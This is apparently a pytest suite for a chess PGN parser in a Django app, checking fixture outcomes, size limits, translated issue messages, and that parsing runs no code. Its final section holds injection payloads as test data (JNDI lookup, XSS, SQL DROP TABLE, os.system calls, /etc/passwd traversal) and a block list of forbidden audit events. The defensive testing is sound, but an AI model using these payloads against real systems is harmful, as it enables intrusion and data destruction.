"""The PGN parser against fixture files: predictable outcomes, bounded work, and no execution (ADR-0019).

Each file in ``tests/fixtures/pgn`` holds games that are valid, incomplete, malformed, in another variant,
with contradictory results or with content that imitates code. Every game's outcome was worked out by hand
and is written below; the parser must produce exactly that, every time.
"""

from __future__ import annotations

import ast
import io
import sys
import threading
from collections.abc import Iterator
from contextlib import contextmanager
from pathlib import Path
from typing import Any

import chess
import chess.pgn
import pytest
from django.utils import translation

from apps.games import pgn
from apps.games.pgn import ISSUE_CODES, ParsedGame, parse_pgn, split_games

FIXTURES = Path(__file__).parent / "fixtures" / "pgn"
LIMITS = {"max_games": 50, "max_plies": 600}

Issue = tuple[str, int | None, dict[str, Any]]
# (White tag, importable, plies, result, final status, issues in order)
Outcome = tuple[str, bool, int, str, str, list[Issue]]

EXPECTED: dict[str, list[Outcome]] = {
    "annotated.pgn": [
        ("Paul Morphy", True, 33, "1-0", "checkmate", [("variations_ignored", None, {"count": 1})]),
    ],
    "multiple.pgn": [
        ("Alice", True, 14, "0-1", "checkmate", []),
        ("Carla", True, 1, "1-0", "checkmate", []),
        ("Erik", True, 8, "1-0", "ongoing", []),
        ("?", True, 4, "*", "ongoing", [("no_result", None, {})]),
    ],
    "incomplete.pgn": [
        ("Ana", True, 3, "1-0", "ongoing", [("missing_termination", None, {})]),
        ("Cara", False, 0, "*", "ongoing", [("no_moves", None, {})]),
        ("Eve", True, 4, "*", "ongoing", [("no_result", None, {})]),
        ("?", False, 0, "*", "ongoing", [("unreadable_tag", None, {"line": '[White "Gus'}), ("no_moves", None, {})]),
    ],
    "malformed.pgn": [
        ("Illegal", False, 8, "*", "ongoing", [("illegal_move", 9, {"move": "5.", "san": "Ke3"})]),
        ("Ambiguous", False, 4, "*", "ongoing", [("ambiguous_move", 5, {"move": "3.", "san": "Nd2"})]),
        ("Drop", False, 2, "*", "ongoing", [("invalid_notation", 3, {"move": "2.", "san": "N@f3"})]),
        ("Null", False, 1, "*", "ongoing", [("null_move", 2, {"move": "1..."})]),
        ("Open", False, 3, "*", "ongoing", [("unclosed_comment", 4, {"move": "2..."})]),
        ("After", True, 3, "1-0", "ongoing", []),
        ("Tight", True, 7, "1-0", "checkmate", []),
        ("Tight", True, 4, "0-1", "checkmate", []),
        ("Side line", True, 3, "*", "ongoing", [("no_result", None, {}), ("variations_ignored", None, {"count": 1})]),
        ("?", True, 2, "*", "ongoing", [("unreadable_tag", None, {"line": '[White "Broken]'}), ("no_result", None, {})]),
        ("Same", True, 2, "*", "ongoing", [("no_result", None, {})]),
        ("Blank", True, 8, "1/2-1/2", "ongoing", []),
    ],
    "variants.pgn": [
        ("Fischer", False, 0, "*", "ongoing", [("unsupported_variant", None, {"variant": "Chess960"})]),
        ("Crazy", False, 0, "*", "ongoing", [("unsupported_variant", None, {"variant": "Crazyhouse"})]),
        ("Atomic", False, 0, "*", "ongoing", [("unsupported_variant", None, {"variant": "Atomic"})]),
        ("Bug", False, 0, "*", "ongoing", [("unsupported_variant", None, {"variant": "Bughouse"})]),
        ("Standard", True, 1, "1-0", "checkmate", []),
        ("Unreadable", False, 0, "*", "ongoing", [("invalid_fen", None, {})]),
        ("No", False, 0, "*", "ongoing", [("illegal_position", None, {})]),
        ("Wrong side", False, 0, "*", "ongoing", [("illegal_position", None, {})]),
    ],
    "results.pgn": [
        ("Tag", True, 2, "1-0", "ongoing", [("result_mismatch", None, {"tag": "1-0", "movetext": "0-1"})]),
        ("Fool", True, 4, "1-0", "checkmate", [("checkmate_result", None, {"result": "1-0"})]),
        ("Loyd", True, 19, "1-0", "stalemate", [("draw_result", None, {"result": "1-0"})]),
        ("Odd", True, 2, "*", "ongoing", [("unknown_result", None, {"result": "1-0 on time"}), ("no_result", None, {})]),
        ("Scholar", True, 7, "*", "checkmate", [("checkmate_result", None, {"result": "*"})]),
        ("Bare", True, 1, "1-0", "insufficient_material", [("draw_result", None, {"result": "1-0"})]),
        ("Repeat", True, 8, "1/2-1/2", "threefold_repetition", []),
    ],
    "special_moves.pgn": [
        ("Castler", True, 14, "*", "ongoing", [("no_result", None, {})]),
        ("Passer", True, 6, "*", "ongoing", [("no_result", None, {})]),
        ("Promoter", True, 9, "*", "ongoing", [("no_result", None, {})]),
        ("Fool", True, 4, "0-1", "checkmate", []),
        ("Loyd", True, 19, "1/2-1/2", "stalemate", []),
        ("Blocked", False, 2, "*", "ongoing", [("illegal_move", 3, {"move": "2.", "san": "O-O"})]),
        ("Late", False, 6, "*", "ongoing", [("illegal_move", 7, {"move": "4.", "san": "exd6"})]),
        ("Unnamed", False, 8, "*", "ongoing", [("illegal_move", 9, {"move": "5.", "san": "hxg8"})]),
    ],
    # python-chess passes over what it cannot read: "Кf3" came back as the pawn move f3 (F-17-1).
    "notation.pgn": [
        ("Russian letters", False, 2, "*", "ongoing", [("invalid_notation", 3, {"move": "2.", "san": "Кf3"})]),
        ("German letters", False, 2, "*", "ongoing", [("invalid_notation", 3, {"move": "2.", "san": "Sf3"})]),
        ("Figurines", False, 2, "*", "ongoing", [("invalid_notation", 3, {"move": "2.", "san": "♘f3"})]),
        ("Small letter", False, 2, "*", "ongoing", [("invalid_notation", 3, {"move": "2.", "san": "nf3"})]),
        ("No such square", False, 2, "*", "ongoing", [("invalid_notation", 3, {"move": "2.", "san": "Nf9"})]),
        ("Loose words", False, 3, "1-0", "ongoing", [("invalid_notation", 4, {"move": "2...", "san": "Black"})]),
        ("Illegal first", False, 2, "*", "ongoing", [("illegal_move", 3, {"move": "2.", "san": "Ke3"})]),
        ("Long notation", False, 2, "*", "ongoing", [("illegal_move", 3, {"move": "2.", "san": "e2e4"})]),
        ("Move after the result", False, 2, "1-0", "ongoing", [("invalid_notation", 3, {"move": "2.", "san": "Кf3"})]),
        (
            "Words where they belong", True, 6, "1-0", "ongoing",
            [("variations_ignored", None, {"count": 1})],
        ),
    ],
    "hostile.pgn": [
        ("{{7*7}} ${jndi:ldap://example.invalid/a}", True, 7, "1-0", "checkmate", []),
    ],
}


def read(name: str) -> str:
    return (FIXTURES / name).read_text(encoding="utf-8")


def outcome(game: ParsedGame) -> Outcome:
    issues = [(i.code, i.ply, i.params) for i in game.issues]
    return (game.headers.get("White", ""), game.is_valid, len(game.moves), game.result, game.final_status, issues)


def test_every_fixture_has_expectations() -> None:
    assert sorted(p.name for p in FIXTURES.glob("*.pgn")) == sorted(EXPECTED)


@pytest.mark.parametrize("name", sorted(EXPECTED))
def test_each_game_has_its_expected_outcome(name: str) -> None:
    result = parse_pgn(read(name), **LIMITS)
    assert not result.truncated
    assert [g.index for g in result.games] == list(range(len(result.games)))
    assert [outcome(g) for g in result.games] == EXPECTED[name]


@pytest.mark.parametrize("name", sorted(EXPECTED))
def test_outcomes_are_deterministic_and_independent_of_neighbours(name: str) -> None:
    text = read(name)
    together = [outcome(g) for g in parse_pgn(text, **LIMITS).games]
    assert [outcome(g) for g in parse_pgn(text, **LIMITS).games] == together
    alone = [outcome(g) for raw in split_games(text) for g in parse_pgn(raw.text(), **LIMITS).games]
    assert alone == together


def test_an_importable_game_replays_to_its_stored_positions() -> None:
    for name in EXPECTED:
        for game in parse_pgn(read(name), **LIMITS).games:
            if not game.is_valid:
                continue
            board = chess.Board(game.initial_fen)
            for move in game.moves:
                assert board.san(chess.Move.from_uci(move.uci)) == move.san
                board.push_uci(move.uci)
                assert board.fen() == move.fen_after
            stored = chess.pgn.read_game(io.StringIO(game.normalized_pgn))
            assert stored is not None and [m.uci() for m in stored.mainline_moves()] == [m.uci for m in game.moves]


# --- what is kept from a game ------------------------------------------------------------------------


def test_comments_and_annotation_symbols_are_kept_without_engine_evaluations() -> None:
    game = parse_pgn(read("annotated.pgn"), **LIMITS).games[0]
    assert game.comment == "Played in a box at the Paris Opera during a performance."
    by_ply = {m.ply: m for m in game.moves}
    assert (by_ply[6].san, by_ply[6].comment, by_ply[6].nags) == (
        "Bg4", "Better is 3...exd4.", (chess.pgn.NAG_DUBIOUS_MOVE,)
    )
    assert (by_ply[13].san, by_ply[13].nags) == ("Qb3", (chess.pgn.NAG_GOOD_MOVE,))
    assert (by_ply[18].san, by_ply[18].nags) == ("b5", (chess.pgn.NAG_MISTAKE,))
    assert (by_ply[31].san, by_ply[31].nags) == ("Qb8+", (chess.pgn.NAG_BRILLIANT_MOVE,))
    # The side line's comment and the `; and mate` line comment are not part of the main line's words.
    assert all("trades queens" not in m.comment and "and mate" not in m.comment for m in game.moves)
    assert game.headers["Annotator"] == "ChessLens tests"


def test_clocks_are_read_and_other_engines_evaluations_are_dropped() -> None:
    game = parse_pgn(read("multiple.pgn"), **LIMITS).games[0]
    assert game.has_clock and game.moves[0].clock_seconds == 300 and game.moves[-1].clock_seconds == 270
    assert all(m.comment == "" for m in game.moves)  # only [%eval] and [%clk] were in them
    assert (game.moves[6].san, game.moves[6].nags) == ("Nxe5", (chess.pgn.NAG_BLUNDER,))
    assert "[%" not in game.normalized_pgn and "{" not in game.normalized_pgn


def test_a_long_comment_and_long_tags_are_shortened_with_a_warning() -> None:
    text = f'[White "{"W" * 500}"]\n[Black "b"]\n\n1. e4 {{{"word " * 400}}} e5 *'
    game = parse_pgn(text, **LIMITS).games[0]
    assert len(game.moves[0].comment) == pgn.MAX_COMMENT and game.moves[0].comment.endswith("…")
    assert len(game.headers["White"]) == pgn.MAX_HEADER_VALUE
    # The stored copy has the shortened tag and the shortened comment, not the originals.
    assert f'[White "{"W" * pgn.MAX_HEADER_VALUE}"]' in game.normalized_pgn and "W" * 201 not in game.normalized_pgn
    assert game.moves[0].comment in game.normalized_pgn and "word " * 250 not in game.normalized_pgn
    assert {"tags_shortened", "comment_shortened"} <= {i.code for i in game.issues}
    assert game.is_valid


def test_comments_past_the_limit_are_dropped_with_a_warning() -> None:
    game = parse_pgn('[White "a"]\n\n' + "{c} " * 5_000 + "1. e4 " + "{x} " * 5_000 + "*", **LIMITS).games[0]
    assert game.is_valid and game.comment == " ".join(["c"] * pgn.MAX_COMMENTS)[: pgn.MAX_COMMENT - 1] + "…"
    assert game.moves[0].comment == ""  # every comment slot went to the ones before the first move
    assert ("comments_dropped", None, {"limit": pgn.MAX_COMMENTS}) in [(i.code, i.ply, i.params) for i in game.issues]


def test_invisible_and_control_characters_are_removed_from_comments() -> None:
    game = parse_pgn('[White "a"]\n\n1. e4 {left\u202eright\u200b\x07 ok} *', **LIMITS).games[0]
    assert game.moves[0].comment == "leftright ok"


# --- limits ------------------------------------------------------------------------------------------


@contextmanager
def counted_san_parses() -> Iterator[list[str]]:
    seen: list[str] = []
    original = chess.Board.parse_san

    def parse_san(board: chess.Board, san: str) -> chess.Move:
        seen.append(san)
        return original(board, san)

    chess.Board.parse_san = parse_san  # type: ignore[method-assign]
    try:
        yield seen
    finally:
        chess.Board.parse_san = original  # type: ignore[method-assign]


def test_a_game_past_the_ply_limit_is_not_read_past_it() -> None:
    shuffle = "Nf3 Nf6 Ng1 Ng8 " * 25_000  # 100,000 legal half-moves, about 400 KB
    with counted_san_parses() as parses:
        game = parse_pgn(f'[White "a"]\n\n{shuffle}*', max_games=5, max_plies=600).games[0]
    assert len(parses) == 600
    assert len(game.moves) == 600 and not game.is_valid
    assert [(i.code, i.ply, i.params) for i in game.issues if i.severity == "error"] == [
        ("too_long", 601, {"limit": 600})
    ]


def test_side_lines_are_never_parsed() -> None:
    side_lines = "(1. d4 d5 2. c4 (2. Nf3 Nf6) e6) " * 2_000
    with counted_san_parses() as parses:
        game = parse_pgn(f'[White "a"]\n\n1. e4 {side_lines} e5 2. Nf3 *', **LIMITS).games[0]
    assert parses == ["e4", "e5", "Nf3"]
    assert game.is_valid
    assert ("variations_ignored", None, {"count": 2_000}) in [(i.code, i.ply, i.params) for i in game.issues]


def test_more_games_than_allowed_are_reported_as_truncated() -> None:
    result = parse_pgn(read("malformed.pgn"), max_games=3, max_plies=600)
    assert [g.headers["White"] for g in result.games] == ["Illegal", "Ambiguous", "Drop"] and result.truncated


# --- issues ------------------------------------------------------------------------------------------


def test_every_issue_code_is_produced_by_a_fixture_or_a_case_above() -> None:
    produced = {i.code for name in EXPECTED for g in parse_pgn(read(name), **LIMITS).games for i in g.issues}
    produced |= {"too_long", "tags_shortened", "comment_shortened", "comments_dropped"}  # generated above
    # python-chess reports move errors with three exception types; anything else falls back to this code.
    fallback = pgn._error_issue(ValueError("unexpected"), chess.Board(), 1, "")
    assert (fallback.code, fallback.params) == ("unreadable_moves", {"move": "1."})
    assert produced | {"unreadable_moves"} == ISSUE_CODES


def test_issue_messages_follow_the_language_and_keep_their_parameters() -> None:
    text = read("malformed.pgn") + "\n\n" + read("results.pgn")
    english = parse_pgn(text, **LIMITS).games
    with translation.override("ru"):
        russian = parse_pgn(text, **LIMITS).games
    for en_game, ru_game in zip(english, russian, strict=True):
        for en, ru in zip(en_game.issues, ru_game.issues, strict=True):
            assert (en.code, en.severity, en.ply, en.params) == (ru.code, ru.severity, ru.ply, ru.params)
            assert en.message != ru.message and any("а" <= ch <= "я" for ch in ru.message.lower())
            assert all(str(value) in ru.message for value in ru.params.values())


def test_an_issue_serialises_to_the_documented_shape() -> None:
    issue = parse_pgn(read("malformed.pgn"), **LIMITS).games[0].issues[0]
    assert issue.to_dict() == {
        "code": "illegal_move", "severity": "error", "ply": 9, "params": {"move": "5.", "san": "Ke3"},
        "message": "Move 5. 'Ke3' is not a legal move in that position.",
    }


# --- content is only ever data -----------------------------------------------------------------------

# Audit events (https://docs.python.org/3/library/audit_events.html) that would mean the parser ran,
# imported, opened or sent something.
FORBIDDEN_EVENTS = {
    "exec", "compile", "import", "open", "os.system", "os.exec", "os.posix_spawn", "os.spawn", "os.fork",
    "subprocess.Popen", "socket.connect", "socket.getaddrinfo", "ctypes.dlopen", "pickle.find_class",
    "marshal.loads", "os.remove", "os.rename", "os.mkdir", "shutil.rmtree", "urllib.Request",
}
_watch: dict[str, Any] = {"thread": None, "events": []}


def _audit(event: str, args: tuple[Any, ...]) -> None:
    if _watch["thread"] == threading.get_ident() and event in FORBIDDEN_EVENTS:
        _watch["events"].append((event, repr(args)[:120]))


sys.addaudithook(_audit)  # cannot be removed; it records only while a test watches its own thread


@contextmanager
def watching() -> Iterator[list[tuple[str, str]]]:
    _watch["events"] = []
    _watch["thread"] = threading.get_ident()
    try:
        yield _watch["events"]
    finally:
        _watch["thread"] = None


def test_parsing_hostile_content_runs_nothing_and_touches_nothing() -> None:
    texts = [read(name) for name in sorted(EXPECTED)]
    for language in ("en", "ru"):  # load the code and the message catalogues before watching
        with translation.override(language):
            for text in texts:
                parse_pgn(text, **LIMITS)
    with watching() as events, translation.override("ru"):
        games = [g for text in texts for g in parse_pgn(text, **LIMITS).games]
    assert events == []
    assert len(games) == sum(len(outcomes) for outcomes in EXPECTED.values())
    assert not Path("/tmp/chesslens-pgn-must-not-run").exists()  # noqa: S108  # the file hostile.pgn asks for


def test_the_watch_sees_what_it_is_meant_to_see(tmp_path: Path) -> None:
    with watching() as events:
        (tmp_path / "probe.txt").write_text("x", encoding="utf-8")
        exec("1 + 1")  # noqa: S102  # nosec B102: a constant, to prove the audit hook reports exec
    assert [event for event, _ in events] == ["open", "compile", "exec"]


def test_hostile_text_comes_back_as_plain_text() -> None:
    game = parse_pgn(read("hostile.pgn"), **LIMITS).games[0]
    assert game.headers["Event"] == "<script>alert('pgn')</script>"
    assert game.headers["Site"] == "'; DROP TABLE games_game; --"
    assert game.headers["Black"] == "__import__('os').system('touch /tmp/chesslens-pgn-must-not-run')"
    assert game.headers["Annotator"] == "../../../../etc/passwd"
    assert game.comment == "exec(compile(\"import os; os.system('id')\", \"x\", \"exec\"))"
    assert game.moves[-1].comment == "<img src=x onerror=alert(1)>"
    assert all("os.system" not in m.comment for m in game.moves)  # the `;` line comment is dropped


def test_the_parser_module_cannot_run_code_or_reach_the_system() -> None:
    tree = ast.parse(Path(pgn.__file__).read_text(encoding="utf-8"))
    imported = {
        alias.name.split(".")[0] for node in ast.walk(tree) if isinstance(node, ast.Import) for alias in node.names
    } | {node.module.split(".")[0] for node in ast.walk(tree) if isinstance(node, ast.ImportFrom) and node.module}
    allowed = {"__future__", "io", "re", "collections", "dataclasses", "typing", "chess", "django"}
    assert imported <= allowed
    called = {node.func.id for node in ast.walk(tree) if isinstance(node, ast.Call) and isinstance(node.func, ast.Name)}
    assert not called & {"eval", "exec", "compile", "open", "__import__", "getattr", "setattr", "globals", "vars"}
